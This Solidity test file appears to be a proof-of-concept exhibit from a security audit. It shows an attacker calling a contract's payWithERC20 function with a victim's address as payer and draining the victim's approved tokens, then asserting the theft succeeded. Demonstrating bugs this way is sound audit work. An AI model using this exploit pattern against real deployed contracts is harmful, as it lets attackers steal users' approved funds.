// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_580_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 amount = 100e18;
        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - beforeBal, amount, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
    }
}
